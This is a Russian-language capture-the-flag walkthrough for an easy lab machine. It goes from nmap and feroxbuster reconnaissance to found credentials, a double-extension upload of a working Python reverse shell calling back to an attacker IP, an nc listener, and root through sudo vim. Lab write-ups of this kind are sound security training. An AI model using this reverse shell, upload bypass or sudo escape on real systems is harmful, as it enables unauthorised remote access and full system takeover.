Цель - найти все флаги(получить права доступа пользователя root)(сложность: Easy)

Решение:

1.Найдём IP-адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.16

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.16 -oN PyCTF_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-30 10:22 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 10:22
  Completed NSE at 10:22, 0.00s elapsed
  Initiating NSE at 10:22
  Completed NSE at 10:22, 0.00s elapsed
  Initiating NSE at 10:22
  Completed NSE at 10:22, 0.00s elapsed
  Initiating ARP Ping Scan at 10:22
  Scanning 10.0.2.16 [1 port]
  Completed ARP Ping Scan at 10:22, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 10:22
  Completed Parallel DNS resolution of 1 host. at 10:22, 2.24s elapsed
  Initiating SYN Stealth Scan at 10:22
  Scanning 10.0.2.16 [65535 ports]
  Discovered open port 22/tcp on 10.0.2.16
  Discovered open port 80/tcp on 10.0.2.16
  SYN Stealth Scan Timing: About 12.80% done; ETC: 10:26 (0:03:31 remaining)
  SYN Stealth Scan Timing: About 34.81% done; ETC: 10:25 (0:01:54 remaining)
  SYN Stealth Scan Timing: About 63.84% done; ETC: 10:24 (0:00:52 remaining)
  Discovered open port 55555/tcp on 10.0.2.16
  Completed SYN Stealth Scan at 10:24, 124.16s elapsed (65535 total ports)
  Initiating Service scan at 10:24
  Scanning 3 services on 10.0.2.16
  Completed Service scan at 10:24, 6.14s elapsed (3 services on 1 host)
  NSE: Script scanning 10.0.2.16.
  Initiating NSE at 10:24
  Completed NSE at 10:24, 5.04s elapsed
  Initiating NSE at 10:24
  Completed NSE at 10:24, 0.02s elapsed
  Initiating NSE at 10:24
  Completed NSE at 10:24, 0.00s elapsed
  Nmap scan report for 10.0.2.16
  Host is up (0.00084s latency).
  Not shown: 65531 filtered tcp ports (no-response)
  PORT      STATE  SERVICE VERSION
  21/tcp    closed ftp
  22/tcp    open   ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   256 c3:f4:66:be:6c:f5:9f:6c:2e:bb:50:a3:28:57:a7:ac (ECDSA)
  |_  256 15:af:69:59:71:6d:40:4d:05:26:14:33:af:db:7c:01 (ED25519)
  80/tcp    open   http    Apache httpd 2.4.52 ((Ubuntu))
  | http-methods: 
  |_  Supported Methods: POST OPTIONS HEAD GET
  |_http-title: \xD0\x9E\xD1\x81\xD0\xBD\xD0\xBE\xD0\xB2\xD1\x8B Python
  |_http-server-header: Apache/2.4.52 (Ubuntu)
  | http-robots.txt: 1 disallowed entry 
  |_/cHl0aG9u/
  55555/tcp open   http    Werkzeug httpd 3.0.3 (Python 3.10.12)
  |_http-title: \xD0\x92\xD1\x85\xD0\xBE\xD0\xB4
  |_http-server-header: Werkzeug/3.0.3 Python/3.10.12
  | http-methods: 
  |_  Supported Methods: HEAD GET OPTIONS
  MAC Address: 08:00:27:55:6E:1A (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 10:24
  Completed NSE at 10:24, 0.00s elapsed
  Initiating NSE at 10:24
  Completed NSE at 10:24, 0.00s elapsed
  Initiating NSE at 10:24
  Completed NSE at 10:24, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 138.02 seconds
             Raw packets sent: 131161 (5.771MB) | Rcvd: 99 (3.960KB)
```

3.Зайдём сначала на порт 80 по http:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/170b540f-505c-40e1-b1d7-55f20b223687" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/bfb8ad95-713c-41d7-8df4-570f039d14a5" />
Здесь, в общем ничего интересного

4.Зайдём на порт 55555 по http:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/120ae799-bb37-4d16-87fe-1ee6ae81a3b8" />
Вот это интереснее - вход по логину и паролю

5.Пробрутфорсим директории по 80му порту:
```bash
  feroxbuster -u http://10.0.2.16/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.16/
   🚩  In-Scope Url          │ 10.0.2.16
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       31w      271c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       28w      274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET      104l      249w     3170c http://10.0.2.16/
  301      GET        9l       28w      309c http://10.0.2.16/cHl0aG9u => http://10.0.2.16/cHl0aG9u/
  301      GET        9l       28w      307c http://10.0.2.16/hidden => http://10.0.2.16/hidden/
  [####################] - 39s    90004/90004   0s      found:3       errors:10570  
  [####################] - 39s    30000/30000   778/s   http://10.0.2.16/ 
  [####################] - 39s    30000/30000   777/s   http://10.0.2.16/cHl0aG9u/ 
  [####################] - 38s    30000/30000   787/s   http://10.0.2.16/hidden/
```
Здесь мы нашли интересные директории:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/46a19521-9962-4a77-beb1-0bc343f80576" />
Во-первых, это первый флаг
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/6cf23f39-4272-4be3-8ece-2479462df155" />
Во-вторых, это данные для входа в login:password в 55555(кстати, эту скрытую директорию можно было увидеть и через вывод nmap, в разделе найденного robots.txt)

6.Вошли в аккаунт:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/937a73af-a4f4-49ea-9509-2df1bc06ca34" />
Видим, что нужно подгрузить python файл, да и с дополнительным расширением, чтобы принял проверку. Для этого напишем специальный rev_shell.py.py:
```python
  import socket
  import subprocess
  import os
  
  def main():
      # Параметры
      MY_IP = "10.0.2.15" 
      PORT = 9001      
  
      # Создаём сокет и подключаемся
      s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      s.connect((MY_IP, PORT))
  
      # Перенаправляем стандартные потоки (stdin, stdout, stderr) на сокет
      os.dup2(s.fileno(), 0)
      os.dup2(s.fileno(), 1)
      os.dup2(s.fileno(), 2)
  
      # Запускаем оболочку /bin/sh
      subprocess.call(["/bin/sh", "-i"])
  
  if __name__ == "__main__":
      main()
```

7.Теперь, включив на своей атакующей машине ```bash nc -lvnp 9001```, подгружаем файл на сайт, запускаем его и ловим соединение в терминале атакующей машины:
```bash
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.16] 43474
  /bin/sh: 0: can't access tty; job control turned off
  $ id
  uid=1001(py) gid=1001(py) groups=1001(py)
  $ whoami
  py
```

8.Проверяем ```bash sudo -l```:
```bash
  Matching Defaults entries for py on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
      use_pty
  
  User py may run the following commands on ctf:
      (ALL) NOPASSWD: /usr/bin/vim
```
Отлично! Vim используется без ввода пароля для sudo

9.На GTFObins ищем вектор атаки для данной ситуации, коем является - ```bash sudo vim -c ':!/bin/bash':
```bash
$ sudo vim -c ':!/bin/bash'
Vim: Warning: Output is not to a terminal
Vim: Warning: Input is not from a terminal

E558: Terminal entry not found in terminfo
'unknown' not known. Available builtin terminals are:
    builtin_amiga
    builtin_ansi
    builtin_pcansi
    builtin_win32
    builtin_vt320
    builtin_vt52
    builtin_xterm
    builtin_iris-ansi
    builtin_debug
    builtin_dumb
defaulting to 'ansi'

:!/bin/bash
sudo whoami
root
id
uid=0(root) gid=0(root) groups=0(root)
sudo -l
Matching Defaults entries for root on ctf:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User root may run the following commands on ctf:
    (ALL : ALL) ALL
cd /root
ls
root.txt
snap
cat root.txt
CTF{>>>print('R00T!!!!!')}
```
Мы и стали root, и получили последний флаг)
